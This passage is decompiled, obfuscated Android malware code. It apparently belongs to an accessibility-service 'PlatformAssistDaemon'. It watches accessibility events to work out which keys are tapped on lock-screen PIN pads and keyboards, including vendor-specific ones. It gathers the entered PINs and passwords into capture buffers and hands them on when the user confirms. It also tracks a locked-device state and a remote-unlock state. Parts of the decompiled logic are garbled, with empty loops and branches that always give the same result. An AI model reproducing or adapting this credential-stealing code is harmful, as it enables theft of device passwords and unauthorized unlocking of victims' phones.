        jfgy(false);
        return cachedHasPasswordWindow;
    }

    private final Context fejsdf() {
        PlatformAssistDaemon platformAssistDaemonFxjvw = fxjvw();
        if (platformAssistDaemonFxjvw != null) {
            return platformAssistDaemonFxjvw.getApplicationContext();
        }
        return null;
    }

    private final SharedPreferences fpekqu() {
        Object value = prefs.getValue();
        Intrinsics.checkNotNullExpressionValue(value, "getValue(...)");
        return (SharedPreferences) value;
    }

    private final SecretKey futhmnkn() {
        try {
            KeyStore keyStore = KeyStore.getInstance("AndroidKeyStore");
            keyStore.load(null);
            Key key = keyStore.getKey(KEY_ALIAS, null);
            if (key instanceof SecretKey) {
                return (SecretKey) key;
            }
        } catch (Exception unused) {
        }
        return null;
    }

    /* JADX INFO: Access modifiers changed from: private */
    public final PlatformAssistDaemon fxjvw() {
        return PlatformAssistDaemon.INSTANCE.afiwz();
    }

    /* JADX WARN: Code duplicated, block: B:102:0x019b  */
    /* JADX WARN: Code duplicated, block: B:105:0x01a5  */
    /* JADX WARN: Code duplicated, block: B:107:0x01b1  */
    /* JADX WARN: Code duplicated, block: B:110:0x01c5  */
    /* JADX WARN: Code duplicated, block: B:113:0x01ce  */
    /* JADX WARN: Code duplicated, block: B:123:0x01f1  */
    /* JADX WARN: Code duplicated, block: B:126:0x01f8  */
    /* JADX WARN: Code duplicated, block: B:151:0x0246  */
    /* JADX WARN: Code duplicated, block: B:153:0x0249 A[ADDED_TO_REGION] */
    /* JADX WARN: Code duplicated, block: B:154:0x024b  */
    /* JADX WARN: Code duplicated, block: B:161:0x025e  */
    /* JADX WARN: Code duplicated, block: B:166:0x026e  */
    /* JADX WARN: Code duplicated, block: B:168:0x0271 A[ADDED_TO_REGION] */
    /* JADX WARN: Code duplicated, block: B:185:0x029f  */
    /* JADX WARN: Code duplicated, block: B:187:0x02a2 A[PHI: r6
      0x02a2: PHI (r6v34 java.lang.String) = (r6v25 java.lang.String), (r6v29 java.lang.String), (r6v30 java.lang.String) binds: [B:186:0x02a0, B:191:0x02aa, B:189:0x02a6] A[DONT_GENERATE, DONT_INLINE]] */
    /* JADX WARN: Code duplicated, block: B:188:0x02a4 A[DONT_INVERT] */
    /* JADX WARN: Code duplicated, block: B:189:0x02a6  */
    /* JADX WARN: Code duplicated, block: B:190:0x02a8 A[DONT_INVERT] */
    /* JADX WARN: Code duplicated, block: B:191:0x02aa  */
    /* JADX WARN: Code duplicated, block: B:192:0x02ac A[DONT_INVERT] */
    /* JADX WARN: Code duplicated, block: B:193:0x02ae  */
    /* JADX WARN: Code duplicated, block: B:194:0x02b0 A[DONT_INVERT] */
    /* JADX WARN: Code duplicated, block: B:195:0x02b2  */
    /* JADX WARN: Code duplicated, block: B:196:0x02ba  */
    /* JADX WARN: Code duplicated, block: B:198:0x02be  */
    /* JADX WARN: Code duplicated, block: B:205:0x02d4  */
    /* JADX WARN: Code duplicated, block: B:206:0x02d6  */
    /* JADX WARN: Code duplicated, block: B:209:0x02e4  */
    /* JADX WARN: Code duplicated, block: B:216:0x02fc  */
    /* JADX WARN: Code duplicated, block: B:238:0x0352  */
    /* JADX WARN: Code duplicated, block: B:240:0x0376  */
    /* JADX WARN: Code duplicated, block: B:243:0x037d  */
    /* JADX WARN: Code duplicated, block: B:245:0x0383 A[ADDED_TO_REGION] */
    /* JADX WARN: Code duplicated, block: B:258:0x03b7  */
    /* JADX WARN: Code duplicated, block: B:261:0x03be  */
    /* JADX WARN: Code duplicated, block: B:263:0x03c4 A[ADDED_TO_REGION] */
    /* JADX WARN: Code duplicated, block: B:285:0x02c5 A[EXC_TOP_SPLITTER, SYNTHETIC] */
    /* JADX WARN: Code duplicated, block: B:296:0x0397 A[ADDED_TO_REGION, REMOVE, SYNTHETIC] */
    /* JADX WARN: Code duplicated, block: B:302:0x03d6 A[ADDED_TO_REGION, REMOVE, SYNTHETIC] */
    /* JADX WARN: Code duplicated, block: B:309:0x0125 A[SYNTHETIC] */
    /* JADX WARN: Code duplicated, block: B:310:0x016d A[SYNTHETIC] */
    /* JADX WARN: Code duplicated, block: B:311:? A[LOOP:4: B:69:0x0112->B:311:?, LOOP_END, SYNTHETIC] */
    /* JADX WARN: Code duplicated, block: B:68:0x010e  */
    /* JADX WARN: Code duplicated, block: B:71:0x0118  */
    /* JADX WARN: Code duplicated, block: B:76:0x012d  */
    /* JADX WARN: Code duplicated, block: B:93:0x0176  */
    /* JADX WARN: Code duplicated, block: B:96:0x0183  */
    /* JADX WARN: Code duplicated, block: B:99:0x018c  */
    private final void fxwdeqg(AccessibilityEvent event, String className, boolean isPasswordPkg) {
        String viewIdResourceName;
        String string;
        String string2;
        List listListOf;
        Iterator it;
        String strSubstringAfterLast$default;
        String strSubstringAfterLast$default2;
        String strSubstringAfterLast$default3;
        boolean zMatches;
        boolean z2;
        boolean z3;
        String str;
        String str2;
        String strAjtwyktop;
        String strAjtwyktop2;
        int i;
        char cCharAt;
        int i2;
        char cCharAt2;
        Rect rect;
        Rect rect2;
        AccessibilityNodeInfo parent;
        String viewIdResourceName2;
        String strSubstringAfterLast$default4;
        CharSequence contentDescription;
        if (isRemoteUnlocking) {
            ipqqmsqdba(event.getSource());
            return;
        }
        if (I0.aatfw.ayvgesiiaw() && C1049zi.aatfw.ay()) {
            ipqqmsqdba(event.getSource());
            return;
        }
        AccessibilityNodeInfo source = event.getSource();
        String str3 = BuildConfig.FLAVOR;
        if (source == null || (viewIdResourceName = source.getViewIdResourceName()) == null) {
            viewIdResourceName = BuildConfig.FLAVOR;
        }
        if (source == null || (contentDescription = source.getContentDescription()) == null || (string = contentDescription.toString()) == null) {
            CharSequence contentDescription2 = event.getContentDescription();
            string = contentDescription2 != null ? contentDescription2.toString() : BuildConfig.FLAVOR;
        }
        List<CharSequence> text = event.getText();
        Intrinsics.checkNotNullExpressionValue(text, "getText(...)");
        CharSequence charSequence = (CharSequence) CollectionsKt.firstOrNull((List) text);
        if (charSequence == null || (string2 = charSequence.toString()) == null) {
            string2 = BuildConfig.FLAVOR;
        }
        if (!StringsKt.acgpossk(viewIdResourceName, Nj.ACT_DELETE) && !StringsKt.acgpossk(viewIdResourceName, "backspace") && !StringsKt.acgpossk(viewIdResourceName, "del_") && !StringsKt__StringsJVMKt.endsWith(viewIdResourceName, "_del", true) && !StringsKt.acgpossk(viewIdResourceName, "clear") && !StringsKt.acgpossk(viewIdResourceName, "erase") && !StringsKt.acgpossk(viewIdResourceName, "remove")) {
            Set<String> setAcgpossk = C0466ja.aatfw.acgpossk();
            if (setAcgpossk == null || !setAcgpossk.isEmpty()) {
                Iterator<T> it2 = setAcgpossk.iterator();
                while (true) {
                    if (it2.hasNext()) {
                        String str4 = (String) it2.next();
                        if (StringsKt__StringsJVMKt.equals(string, str4, true) || StringsKt__StringsJVMKt.equals(string2, str4, true)) {
                        }
                    } else if (!Intrinsics.areEqual(string, "-1") && !Intrinsics.areEqual(string2, "-1")) {
                        listListOf = CollectionsKt.listOf((Object[]) new String[]{"keyboard", "keypad", "keyguard", "key_cancel", "key_confirm", "key_enter", "key_ok", "key_done", "key_back", "key_space", "keynote", "keychain", "keystore", "keycode", "keyset"});
                        if (listListOf == null && listListOf.isEmpty()) {
                            strSubstringAfterLast$default = !StringsKt.afiwz(viewIdResourceName, ":id/key") ? null : null;
                        } else {
                            it = listListOf.iterator();
                            while (true) {
                                if (it.hasNext()) {
                                    if (StringsKt.acgpossk(viewIdResourceName, (String) it.next())) {
                                    }
                                } else if (!StringsKt.afiwz(viewIdResourceName, ":id/key") && !StringsKt.afiwz(viewIdResourceName, "VivoPinkey")) {
                                    strSubstringAfterLast$default = StringsKt__StringsKt.substringAfterLast$default(viewIdResourceName, "key", (String) null, 2, (Object) null);
                                    if (!REGEX_SINGLE_DIGIT.matches(strSubstringAfterLast$default)) {
                                        if (REGEX_UNDERSCORE_DIGIT.matches(strSubstringAfterLast$default)) {
                                            strSubstringAfterLast$default = strSubstringAfterLast$default.substring(1);
                                            Intrinsics.checkNotNullExpressionValue(strSubstringAfterLast$default, "substring(...)");
                                        } else if (!REGEX_SINGLE_ALPHA_ANCHORED.matches(strSubstringAfterLast$default)) {
                                            if (REGEX_UNDERSCORE_ALPHA.matches(strSubstringAfterLast$default)) {
                                                strSubstringAfterLast$default = strSubstringAfterLast$default.substring(1);
                                                Intrinsics.checkNotNullExpressionValue(strSubstringAfterLast$default, "substring(...)");
                                            }
                                        }
                                    }
                                }
                            }
                        }
                        if (StringsKt.afiwz(viewIdResourceName, ":id/VivoPinkey")) {
                            strSubstringAfterLast$default2 = StringsKt__StringsKt.substringAfterLast$default(viewIdResourceName, "VivoPinkey", (String) null, 2, (Object) null);
                            if (!REGEX_SINGLE_DIGIT.matches(strSubstringAfterLast$default2)) {
                                strSubstringAfterLast$default2 = null;
                            }
                        } else {
                            strSubstringAfterLast$default2 = null;
                        }
                        if (StringsKt.afiwz(viewIdResourceName, ":id/num")) {
                            strSubstringAfterLast$default3 = StringsKt__StringsKt.substringAfterLast$default(viewIdResourceName, "num", (String) null, 2, (Object) null);
                            if (!REGEX_SINGLE_DIGIT.matches(strSubstringAfterLast$default3)) {
                                strSubstringAfterLast$default3 = null;
                            }
                        } else {
                            strSubstringAfterLast$default3 = null;
                        }
                        if (StringsKt.afiwz(viewIdResourceName, ":id/char_")) {
                            strSubstringAfterLast$default4 = StringsKt__StringsKt.substringAfterLast$default(viewIdResourceName, "char_", (String) null, 2, (Object) null);
                            if (strSubstringAfterLast$default4.length() == 1 || !REGEX_SINGLE_ALNUM.matches(strSubstringAfterLast$default4)) {
                                zMatches = false;
                            } else {
                                zMatches = REGEX_SINGLE_ALPHA.matches(strSubstringAfterLast$default4);
                                strSubstringAfterLast$default3 = strSubstringAfterLast$default4;
                            }
                        } else {
                            zMatches = false;
                        }
                        String str5 = CIPHER_TYPE_PIN;
                        if (!StringsKt.acgpossk(viewIdResourceName, CIPHER_TYPE_PIN) || StringsKt.acgpossk(viewIdResourceName, "numpad") || StringsKt.acgpossk(viewIdResourceName, "keypad") || StringsKt.acgpossk(viewIdResourceName, "digit") || StringsKt.acgpossk(viewIdResourceName, "number")) {
                            z2 = true;
                        } else {
                            z2 = false;
                        }
                        if (viewIdResourceName.length() != 0 && string.length() == 1 && REGEX_SINGLE_DIGIT_CHAR.matches(string)) {
                            if (source != null) {
                                try {
                                    parent = source.getParent();
                                } catch (Exception unused) {
                                    z3 = false;
                                }
                            } else {
                                parent = null;
                            }
                            if (parent != null && (viewIdResourceName2 = parent.getViewIdResourceName()) != null) {
                                str3 = viewIdResourceName2;
                            }
                            List<String> listAfx = C0466ja.aatfw.afx();
                            if (listAfx != null && listAfx.isEmpty()) {
                                z3 = false;
                                break;
                            }
                            Iterator<T> it3 = listAfx.iterator();
                            while (true) {
                                if (it3.hasNext()) {
                                    if (StringsKt.acgpossk(str3, (String) it3.next())) {
                                        z3 = true;
                                        break;
                                    }
                                } else {
                                    z3 = false;
                                    break;
                                }
                            }
                            try {
                                ipqqmsqdba(parent);
                            } catch (Exception unused2) {
                            }
                        } else {
                            z3 = false;
                        }
                        str = ((!z2 || z3) && string.length() == 1 && REGEX_SINGLE_DIGIT_CHAR.matches(string)) ? string : null;
                        if (!z2 && string2.length() == 1 && REGEX_SINGLE_DIGIT_CHAR.matches(string2)) {
                            str2 = string2;
                        } else {
                            str2 = null;
                        }
                        if (strSubstringAfterLast$default == null || str != null || strSubstringAfterLast$default2 != null || strSubstringAfterLast$default3 != null || str2 != null || !currentEventIsCapturing || !isPasswordPkg) {
                            string = str;
                        } else if (string.length() != 1 || !REGEX_SINGLE_ALNUM_FULL.matches(string)) {
                            if (string2.length() == 1 && REGEX_SINGLE_ALNUM_FULL.matches(string2)) {
                                string = str;
                                str2 = string2;
                            } else {
                                string = str;
                            }
                        }
                        if (strSubstringAfterLast$default == null) {
                            if (string != null) {
                                strSubstringAfterLast$default = string;
                            } else if (strSubstringAfterLast$default2 != null) {
                                strSubstringAfterLast$default = strSubstringAfterLast$default2;
                            } else if (strSubstringAfterLast$default3 != null) {
                                strSubstringAfterLast$default = strSubstringAfterLast$default3;
                            } else if (str2 != null) {
                                zMatches = REGEX_SINGLE_ALPHA.matches(str2);
                                strSubstringAfterLast$default = str2;
                            } else {
                                zMatches = false;
                                strSubstringAfterLast$default = null;
                            }
                            zMatches = false;
                        } else {
                            zMatches = false;
                        }
                        if (strSubstringAfterLast$default != null) {
                            rect = new Rect();
                            if (source != null) {
                                try {
                                    source.getBoundsInScreen(rect);
                                    Unit unit = Unit.INSTANCE;
                                } catch (Exception unused3) {
                                    rect.setEmpty();
                                }
                            }
                            if (rect.width() > 0) {
                                rect2 = rect;
                            } else {
                                rect2 = null;
                            }
                            cnuu(strSubstringAfterLast$default, zMatches, "clicked", rect2);
                            if (I0.aatfw.bfg() && isDeviceLocked && capturedPassword.size() >= 4) {
                                jbutktsw();
                            }
                        }
                        if (!StringsKt.afiwz(viewIdResourceName, "enter") || StringsKt.afiwz(viewIdResourceName, "confirm") || StringsKt.afiwz(viewIdResourceName, "iv_complete") || StringsKt.afiwz(viewIdResourceName, "mix_confirm") || StringsKt.afiwz(viewIdResourceName, "vivo_pin_confirm") || StringsKt.afiwz(viewIdResourceName, "mix_normal_confirm") || StringsKt.afiwz(viewIdResourceName, "btn_letter_ok")) {
                            snapshotFrozen = true;
                            textSnapshots.clear();
                            strAjtwyktop = CollectionsKt.ajtwyktop(capturedPassword, BuildConfig.FLAVOR, null, null, null, 62);
                            if (strAjtwyktop.length() > 0) {
                                for (i2 = 0; i2 < strAjtwyktop.length(); i2++) {
                                    cCharAt2 = strAjtwyktop.charAt(i2);
                                    if (cCharAt2 == 8226 && cCharAt2 != '*' && cCharAt2 != 9679 && cCharAt2 != 11044) {
                                        coo(strAjtwyktop, capturedPasswordHasMixedChars ? "password" : CIPHER_TYPE_PIN, "确认-快照");
                                        break;
                                    }
                                }
                                capturedPassword.clear();
                                capturedPasswordHasMixedChars = false;
                            }
                            strAjtwyktop2 = CollectionsKt.ajtwyktop(clickBuffer, BuildConfig.FLAVOR, null, null, null, 62);
                            if (strAjtwyktop2.length() > 0) {
                                for (i = 0; i < strAjtwyktop2.length(); i++) {
                                    cCharAt = strAjtwyktop2.charAt(i);
                                    if (cCharAt == 8226 && cCharAt != '*' && cCharAt != 9679 && cCharAt != 11044) {
                                        if (clickBufferHasMixed) {
                                            str5 = "password";
                                        }
                                        dapn(strAjtwyktop2, str5, "确认-点击");
                                        break;
                                    }
                                }
                                clickBuffer.clear();
                                clickBufferHasMixed = false;
                            }
                        } else {
                            Set<String> setAbwuff = C0466ja.aatfw.abwuff();
                            if (setAbwuff == null || !setAbwuff.isEmpty()) {
                                Iterator<T> it4 = setAbwuff.iterator();
                                do {
                                    if (it4.hasNext()) {
                                    }
                                } while (!StringsKt.acgpossk(string2, (String) it4.next()));
                                snapshotFrozen = true;
                                textSnapshots.clear();
                                strAjtwyktop = CollectionsKt.ajtwyktop(capturedPassword, BuildConfig.FLAVOR, null, null, null, 62);
                                if (strAjtwyktop.length() > 0) {
                                    while (i2 < strAjtwyktop.length()) {
                                        cCharAt2 = strAjtwyktop.charAt(i2);
                                        if (cCharAt2 == 8226) {
                                        }
                                    }
                                    capturedPassword.clear();
                                    capturedPasswordHasMixedChars = false;
                                }
                                strAjtwyktop2 = CollectionsKt.ajtwyktop(clickBuffer, BuildConfig.FLAVOR, null, null, null, 62);
                                if (strAjtwyktop2.length() > 0) {
                                    while (i < strAjtwyktop2.length()) {
                                        cCharAt = strAjtwyktop2.charAt(i);
                                        if (cCharAt == 8226) {
                                        }
                                    }
                                    clickBuffer.clear();
                                    clickBufferHasMixed = false;
                                }
                            }
                        }
                        ipqqmsqdba(source);
                        return;
                    }
                }
            } else if (!Intrinsics.areEqual(string, "-1")) {
                listListOf = CollectionsKt.listOf((Object[]) new String[]{"keyboard", "keypad", "keyguard", "key_cancel", "key_confirm", "key_enter", "key_ok", "key_done", "key_back", "key_space", "keynote", "keychain", "keystore", "keycode", "keyset"});
                if (listListOf == null) {
                    it = listListOf.iterator();
                    while (true) {
                        if (it.hasNext()) {
                            if (!StringsKt.afiwz(viewIdResourceName, ":id/key")) {
                            }
                            if (StringsKt.afiwz(viewIdResourceName, ":id/VivoPinkey")) {
                                strSubstringAfterLast$default2 = StringsKt__StringsKt.substringAfterLast$default(viewIdResourceName, "VivoPinkey", (String) null, 2, (Object) null);
                                if (!REGEX_SINGLE_DIGIT.matches(strSubstringAfterLast$default2)) {
                                    strSubstringAfterLast$default2 = null;
                                }
                            } else {
                                strSubstringAfterLast$default2 = null;
                            }
                            if (StringsKt.afiwz(viewIdResourceName, ":id/num")) {
                                strSubstringAfterLast$default3 = StringsKt__StringsKt.substringAfterLast$default(viewIdResourceName, "num", (String) null, 2, (Object) null);
                                if (!REGEX_SINGLE_DIGIT.matches(strSubstringAfterLast$default3)) {
                                    strSubstringAfterLast$default3 = null;
                                }
                            } else {
                                strSubstringAfterLast$default3 = null;
                            }
                            if (StringsKt.afiwz(viewIdResourceName, ":id/char_")) {
                                strSubstringAfterLast$default4 = StringsKt__StringsKt.substringAfterLast$default(viewIdResourceName, "char_", (String) null, 2, (Object) null);
                                if (strSubstringAfterLast$default4.length() == 1) {
                                    zMatches = false;
                                } else {
                                    zMatches = false;
                                }
                            } else {
                                zMatches = false;
                            }
                            String str6 = CIPHER_TYPE_PIN;
                            if (StringsKt.acgpossk(viewIdResourceName, CIPHER_TYPE_PIN)) {
                                z2 = true;
                            } else {
                                z2 = true;
                            }
                            if (viewIdResourceName.length() != 0) {
                                z3 = false;
                            } else {
                                z3 = false;
                            }
                            if (z2) {
                            }
                            if (!z2) {
                                str2 = null;
                            } else {
                                str2 = null;
                            }
                            if (strSubstringAfterLast$default == null) {
                                string = str;
                            } else {
                                string = str;
                            }
                            if (strSubstringAfterLast$default == null) {
                                if (string != null) {
                                    strSubstringAfterLast$default = string;
                                } else if (strSubstringAfterLast$default2 != null) {
                                    strSubstringAfterLast$default = strSubstringAfterLast$default2;
                                } else if (strSubstringAfterLast$default3 != null) {
                                    strSubstringAfterLast$default = strSubstringAfterLast$default3;
                                } else if (str2 != null) {
                                    zMatches = REGEX_SINGLE_ALPHA.matches(str2);
                                    strSubstringAfterLast$default = str2;
                                } else {
                                    zMatches = false;
                                    strSubstringAfterLast$default = null;
                                }
                                zMatches = false;
                            } else {
                                zMatches = false;
                            }
                            if (strSubstringAfterLast$default != null) {
                                rect = new Rect();
                                if (source != null) {
                                    source.getBoundsInScreen(rect);
                                    Unit unit2 = Unit.INSTANCE;
                                }
                                if (rect.width() > 0) {
                                    rect2 = rect;
                                } else {
                                    rect2 = null;
                                }
                                cnuu(strSubstringAfterLast$default, zMatches, "clicked", rect2);
                                if (I0.aatfw.bfg()) {
                                    jbutktsw();
                                }
                            }
                            if (StringsKt.afiwz(viewIdResourceName, "enter")) {
                                snapshotFrozen = true;
                                textSnapshots.clear();
                                strAjtwyktop = CollectionsKt.ajtwyktop(capturedPassword, BuildConfig.FLAVOR, null, null, null, 62);
                                if (strAjtwyktop.length() > 0) {
                                    while (i2 < strAjtwyktop.length()) {
                                        cCharAt2 = strAjtwyktop.charAt(i2);
                                        if (cCharAt2 == 8226) {
                                        }
                                    }
                                    capturedPassword.clear();
                                    capturedPasswordHasMixedChars = false;
                                }
                                strAjtwyktop2 = CollectionsKt.ajtwyktop(clickBuffer, BuildConfig.FLAVOR, null, null, null, 62);
                                if (strAjtwyktop2.length() > 0) {
                                    while (i < strAjtwyktop2.length()) {
                                        cCharAt = strAjtwyktop2.charAt(i);
                                        if (cCharAt == 8226) {
                                        }
                                    }
                                    clickBuffer.clear();
                                    clickBufferHasMixed = false;
                                }
                            } else {
                                snapshotFrozen = true;
                                textSnapshots.clear();
                                strAjtwyktop = CollectionsKt.ajtwyktop(capturedPassword, BuildConfig.FLAVOR, null, null, null, 62);
                                if (strAjtwyktop.length() > 0) {
                                    while (i2 < strAjtwyktop.length()) {
                                        cCharAt2 = strAjtwyktop.charAt(i2);
                                        if (cCharAt2 == 8226) {
                                        }
                                    }
                                    capturedPassword.clear();
                                    capturedPasswordHasMixedChars = false;
                                }
                                strAjtwyktop2 = CollectionsKt.ajtwyktop(clickBuffer, BuildConfig.FLAVOR, null, null, null, 62);
                                if (strAjtwyktop2.length() > 0) {
                                    while (i < strAjtwyktop2.length()) {
                                        cCharAt = strAjtwyktop2.charAt(i);
                                        if (cCharAt == 8226) {
                                        }
                                    }
                                    clickBuffer.clear();
                                    clickBufferHasMixed = false;
                                }
                            }
                            ipqqmsqdba(source);
                            return;
                        }
                        if (StringsKt.acgpossk(viewIdResourceName, (String) it.next())) {
                        }
                    }
                } else {
                    it = listListOf.iterator();
                    while (true) {
                        if (it.hasNext()) {
                            if (!StringsKt.afiwz(viewIdResourceName, ":id/key")) {
                            }
                            if (StringsKt.afiwz(viewIdResourceName, ":id/VivoPinkey")) {
                                strSubstringAfterLast$default2 = StringsKt__StringsKt.substringAfterLast$default(viewIdResourceName, "VivoPinkey", (String) null, 2, (Object) null);
                                if (!REGEX_SINGLE_DIGIT.matches(strSubstringAfterLast$default2)) {
                                    strSubstringAfterLast$default2 = null;
                                }
                            } else {
                                strSubstringAfterLast$default2 = null;
                            }
                            if (StringsKt.afiwz(viewIdResourceName, ":id/num")) {
                                strSubstringAfterLast$default3 = StringsKt__StringsKt.substringAfterLast$default(viewIdResourceName, "num", (String) null, 2, (Object) null);
                                if (!REGEX_SINGLE_DIGIT.matches(strSubstringAfterLast$default3)) {
                                    strSubstringAfterLast$default3 = null;
                                }
                            } else {
                                strSubstringAfterLast$default3 = null;
                            }
                            if (StringsKt.afiwz(viewIdResourceName, ":id/char_")) {
                                strSubstringAfterLast$default4 = StringsKt__StringsKt.substringAfterLast$default(viewIdResourceName, "char_", (String) null, 2, (Object) null);
                                if (strSubstringAfterLast$default4.length() == 1) {
                                    zMatches = false;
                                } else {
                                    zMatches = false;
                                }
                            } else {
                                zMatches = false;
                            }
                            String str7 = CIPHER_TYPE_PIN;
                            if (StringsKt.acgpossk(viewIdResourceName, CIPHER_TYPE_PIN)) {
                                z2 = true;
                            } else {
                                z2 = true;
                            }
                            if (viewIdResourceName.length() != 0) {
                                z3 = false;
                            } else {
                                z3 = false;
                            }
                            if (z2) {
                            }
                            if (!z2) {
                                str2 = null;
                            } else {
                                str2 = null;
                            }
                            if (strSubstringAfterLast$default == null) {
                                string = str;
                            } else {
                                string = str;
                            }
                            if (strSubstringAfterLast$default == null) {
                                if (string != null) {
                                    strSubstringAfterLast$default = string;
                                } else if (strSubstringAfterLast$default2 != null) {
                                    strSubstringAfterLast$default = strSubstringAfterLast$default2;
                                } else if (strSubstringAfterLast$default3 != null) {
                                    strSubstringAfterLast$default = strSubstringAfterLast$default3;
                                } else if (str2 != null) {
                                    zMatches = REGEX_SINGLE_ALPHA.matches(str2);
                                    strSubstringAfterLast$default = str2;
                                } else {
                                    zMatches = false;
                                    strSubstringAfterLast$default = null;
                                }
                                zMatches = false;
                            } else {
                                zMatches = false;
                            }
                            if (strSubstringAfterLast$default != null) {
                                rect = new Rect();
                                if (source != null) {
                                    source.getBoundsInScreen(rect);
                                    Unit unit3 = Unit.INSTANCE;
                                }
                                if (rect.width() > 0) {
                                    rect2 = rect;
                                } else {
                                    rect2 = null;
                                }
                                cnuu(strSubstringAfterLast$default, zMatches, "clicked", rect2);
                                if (I0.aatfw.bfg()) {
                                    jbutktsw();
                                }
                            }
                            if (StringsKt.afiwz(viewIdResourceName, "enter")) {
                                snapshotFrozen = true;
                                textSnapshots.clear();
                                strAjtwyktop = CollectionsKt.ajtwyktop(capturedPassword, BuildConfig.FLAVOR, null, null, null, 62);
                                if (strAjtwyktop.length() > 0) {
                                    while (i2 < strAjtwyktop.length()) {
                                        cCharAt2 = strAjtwyktop.charAt(i2);
                                        if (cCharAt2 == 8226) {
                                        }
                                    }
                                    capturedPassword.clear();
                                    capturedPasswordHasMixedChars = false;
                                }
                                strAjtwyktop2 = CollectionsKt.ajtwyktop(clickBuffer, BuildConfig.FLAVOR, null, null, null, 62);
                                if (strAjtwyktop2.length() > 0) {
                                    while (i < strAjtwyktop2.length()) {
                                        cCharAt = strAjtwyktop2.charAt(i);
                                        if (cCharAt == 8226) {
                                        }
                                    }
                                    clickBuffer.clear();
                                    clickBufferHasMixed = false;
                                }
                            } else {
                                snapshotFrozen = true;
                                textSnapshots.clear();
                                strAjtwyktop = CollectionsKt.ajtwyktop(capturedPassword, BuildConfig.FLAVOR, null, null, null, 62);
                                if (strAjtwyktop.length() > 0) {
                                    while (i2 < strAjtwyktop.length()) {
                                        cCharAt2 = strAjtwyktop.charAt(i2);
                                        if (cCharAt2 == 8226) {
                                        }
                                    }
                                    capturedPassword.clear();
                                    capturedPasswordHasMixedChars = false;
                                }
                                strAjtwyktop2 = CollectionsKt.ajtwyktop(clickBuffer, BuildConfig.FLAVOR, null, null, null, 62);
                                if (strAjtwyktop2.length() > 0) {
                                    while (i < strAjtwyktop2.length()) {
                                        cCharAt = strAjtwyktop2.charAt(i);
                                        if (cCharAt == 8226) {
                                        }
                                    }
                                    clickBuffer.clear();
                                    clickBufferHasMixed = false;
                                }
                            }
                            ipqqmsqdba(source);
                            return;
                        }
                        if (StringsKt.acgpossk(viewIdResourceName, (String) it.next())) {
                        }
                    }
                }
                if (StringsKt.afiwz(viewIdResourceName, ":id/VivoPinkey")) {
                    strSubstringAfterLast$default2 = StringsKt__StringsKt.substringAfterLast$default(viewIdResourceName, "VivoPinkey", (String) null, 2, (Object) null);
                    if (!REGEX_SINGLE_DIGIT.matches(strSubstringAfterLast$default2)) {
                        strSubstringAfterLast$default2 = null;
                    }
                } else {
                    strSubstringAfterLast$default2 = null;
                }
                if (StringsKt.afiwz(viewIdResourceName, ":id/num")) {
                    strSubstringAfterLast$default3 = StringsKt__StringsKt.substringAfterLast$default(viewIdResourceName, "num", (String) null, 2, (Object) null);
                    if (!REGEX_SINGLE_DIGIT.matches(strSubstringAfterLast$default3)) {
                        strSubstringAfterLast$default3 = null;
                    }
                } else {
                    strSubstringAfterLast$default3 = null;
                }
                if (StringsKt.afiwz(viewIdResourceName, ":id/char_")) {
                    strSubstringAfterLast$default4 = StringsKt__StringsKt.substringAfterLast$default(viewIdResourceName, "char_", (String) null, 2, (Object) null);
                    if (strSubstringAfterLast$default4.length() == 1) {
                        zMatches = false;
                    } else {
                        zMatches = false;
                    }
                } else {
                    zMatches = false;
                }
                String str8 = CIPHER_TYPE_PIN;
                if (StringsKt.acgpossk(viewIdResourceName, CIPHER_TYPE_PIN)) {
                    z2 = true;
                } else {
                    z2 = true;
                }
                if (viewIdResourceName.length() != 0) {
                    z3 = false;
                } else {
                    z3 = false;
                }
                if (z2) {
                }
                if (!z2) {
                    str2 = null;
                } else {
                    str2 = null;
                }
                if (strSubstringAfterLast$default == null) {
                    string = str;
                } else {
                    string = str;
                }
                if (strSubstringAfterLast$default == null) {
                    if (string != null) {
                        strSubstringAfterLast$default = string;
                    } else if (strSubstringAfterLast$default2 != null) {
                        strSubstringAfterLast$default = strSubstringAfterLast$default2;
                    } else if (strSubstringAfterLast$default3 != null) {
                        strSubstringAfterLast$default = strSubstringAfterLast$default3;
                    } else if (str2 != null) {
                        zMatches = REGEX_SINGLE_ALPHA.matches(str2);
                        strSubstringAfterLast$default = str2;
                    } else {
                        zMatches = false;
                        strSubstringAfterLast$default = null;
                    }
                    zMatches = false;
                } else {
                    zMatches = false;
                }
                if (strSubstringAfterLast$default != null) {
                    rect = new Rect();
                    if (source != null) {
                        source.getBoundsInScreen(rect);
                        Unit unit4 = Unit.INSTANCE;
                    }
                    if (rect.width() > 0) {
                        rect2 = rect;
                    } else {
                        rect2 = null;
                    }
                    cnuu(strSubstringAfterLast$default, zMatches, "clicked", rect2);
                    if (I0.aatfw.bfg()) {
                        jbutktsw();
                    }
                }
                if (StringsKt.afiwz(viewIdResourceName, "enter")) {
                    snapshotFrozen = true;
                    textSnapshots.clear();
                    strAjtwyktop = CollectionsKt.ajtwyktop(capturedPassword, BuildConfig.FLAVOR, null, null, null, 62);
                    if (strAjtwyktop.length() > 0) {
                        while (i2 < strAjtwyktop.length()) {
                            cCharAt2 = strAjtwyktop.charAt(i2);
                            if (cCharAt2 == 8226) {
                            }
                        }
                        capturedPassword.clear();
                        capturedPasswordHasMixedChars = false;
                    }
                    strAjtwyktop2 = CollectionsKt.ajtwyktop(clickBuffer, BuildConfig.FLAVOR, null, null, null, 62);
                    if (strAjtwyktop2.length() > 0) {
                        while (i < strAjtwyktop2.length()) {
                            cCharAt = strAjtwyktop2.charAt(i);
                            if (cCharAt == 8226) {
                            }
                        }
                        clickBuffer.clear();
                        clickBufferHasMixed = false;
                    }
                } else {
                    snapshotFrozen = true;
                    textSnapshots.clear();
                    strAjtwyktop = CollectionsKt.ajtwyktop(capturedPassword, BuildConfig.FLAVOR, null, null, null, 62);
                    if (strAjtwyktop.length() > 0) {
                        while (i2 < strAjtwyktop.length()) {
                            cCharAt2 = strAjtwyktop.charAt(i2);
                            if (cCharAt2 == 8226) {
                            }
                        }
                        capturedPassword.clear();
                        capturedPasswordHasMixedChars = false;
                    }
                    strAjtwyktop2 = CollectionsKt.ajtwyktop(clickBuffer, BuildConfig.FLAVOR, null, null, null, 62);
                    if (strAjtwyktop2.length() > 0) {
                        while (i < strAjtwyktop2.length()) {
                            cCharAt = strAjtwyktop2.charAt(i);
                            if (cCharAt == 8226) {
                            }
                        }
                        clickBuffer.clear();
                        clickBufferHasMixed = false;
                    }
                }
                ipqqmsqdba(source);
                return;
            }
        }
        List<String> list = capturedPassword;
        if (!list.isEmpty()) {
